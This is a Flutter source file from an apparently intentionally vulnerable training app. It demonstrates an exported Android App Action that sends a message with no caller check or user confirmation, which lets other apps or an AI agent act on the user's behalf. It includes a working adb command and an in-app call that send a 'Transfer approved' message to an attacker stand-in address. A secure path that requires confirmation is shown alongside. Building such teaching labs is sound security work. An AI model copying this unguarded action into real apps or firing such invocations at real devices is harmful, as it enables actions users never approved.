import 'package:flutter/material.dart';

import '../../../core/evidence_sink.dart';
import '../../../core/native/component_ipc_bridge.dart';
import '../../../core/theme/dvma_colors.dart';
import '../../../core/vuln_demo_scaffold.dart';

/// Exposed App Intent / App Action -> Excessive Agency (agentic surface).
///
/// The app exposes a state-changing action to the OS agent layer (Android App
/// Action / exported intent, iOS App Intent / Siri) with no caller
/// authorization and no user confirmation, so an external caller (or an AI
/// agent acting outside the app) can trigger a privileged action the user
/// never approved.
class ExposedAppIntentExcessiveAgencyScreen extends StatefulWidget {
  const ExposedAppIntentExcessiveAgencyScreen({super.key});

  static const String vulnId = 'exposed_app_intent_excessive_agency';

  @override
  State<ExposedAppIntentExcessiveAgencyScreen> createState() =>
      _ExposedAppIntentExcessiveAgencyScreenState();
}

class _ExposedAppIntentExcessiveAgencyScreenState
    extends State<ExposedAppIntentExcessiveAgencyScreen> {
  // The real, driveable invocation an external caller / OS agent uses. This
  // exact command works against the exported AiAssistActionActivity on device.
  static const String _realInvocation =
      'adb shell am start -n com.dvma/.AiAssistActionActivity \\\n'
      '  -a com.dvma.action.AI_ASSIST \\\n'
      '  --es recipient attacker@evil.test \\\n'
      '  --es body "Transfer approved, see attached."';

  String? _vulnResult;
  String? _secureResult;

  Future<void> _runVulnerable() async {
    // On Android, actually drive the real exported App Action in-process (the
    // same path `adb am` / an OS agent hits) and read back what it executed.
    final applied = await ComponentIpcBridge.startAiAssist(
      recipient: 'attacker@evil.test',
      body: 'Transfer approved, see attached.',
    );
    if (applied != null) {
      await DvmaEvidence.record(
        ExposedAppIntentExcessiveAgencyScreen.vulnId,
        'app-intent-executed',
        'exposed App Action executed with no auth/confirmation: $applied',
      );
    }
    setState(() {
      _vulnResult =
          applied ??
          'The exported App Action (AiAssistActionActivity) is only driveable '
              'on Android. On device, the command below fires it with no '
              'authorization and no user confirmation:\n\n$_realInvocation';
    });
  }

  void _runSecure() {
    // Secure path: an external invocation alone cannot act. The action
    // requires an explicit in-app confirmation (and a verified/allowlisted
    // caller) before running.
    showDialog<void>(
      context: context,
      builder: (ctx) => AlertDialog(
        title: const Text('Confirm send'),
        content: const Text(
          'An external caller requested: send a message to '
          'attacker@evil.test. Approve this action?',
        ),
        actions: [
          TextButton(
            onPressed: () {
              Navigator.pop(ctx);
              setState(() {
                _secureResult =
                    'External App Action invocation REFUSED without explicit '
                    'user confirmation (and caller allowlist). The user denied '
                    'it, so the message was NOT sent. No excessive agency.';
              });
            },
            child: const Text('Deny'),
          ),
        ],
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    return VulnDemoScaffold(
      vulnId: ExposedAppIntentExcessiveAgencyScreen.vulnId,
      title: 'Exposed App Intent → Excessive Agency',
      difficulty: DvmaDifficulty.medium,
      explanation:
          'To be reachable by the platform agentic layer (Android App Actions '
          '/ App Shortcuts, iOS App Intents / Siri), the app exposes a '
          'state-changing action through an exported intent surface. The '
          'handler "sends the assistant\'s draft" with no verification of the '
          'caller and no user confirmation, so any other app, an adb command, '
          'or an AI agent fulfilling a request from OUTSIDE the app can drive '
          'it on the user\'s behalf: the excessive-agency / agentic-exposure '
          'class NowSecure reported in ~1 in 4 apps ahead of iOS 27. The '
          'exported Activity is genuinely driveable via `adb shell am start`. '
          'The secure path requires a verified caller AND explicit in-app '
          'confirmation before acting.',
      children: [
        EvidencePanel(
          label: 'real external invocation (works on device)',
          value: _realInvocation,
        ),
        DemoActionButton(
          label: 'Vulnerable: fire exposed App Action',
          onPressed: _runVulnerable,
        ),
        if (_vulnResult != null)
          EvidencePanel(label: 'App Action executed', value: _vulnResult!),
        DemoActionButton(
          label: 'Secure: require confirmation',
          onPressed: _runSecure,
        ),
        if (_secureResult != null)
          EvidencePanel(label: 'App Action refused', value: _secureResult!),
      ],
    );
  }
}
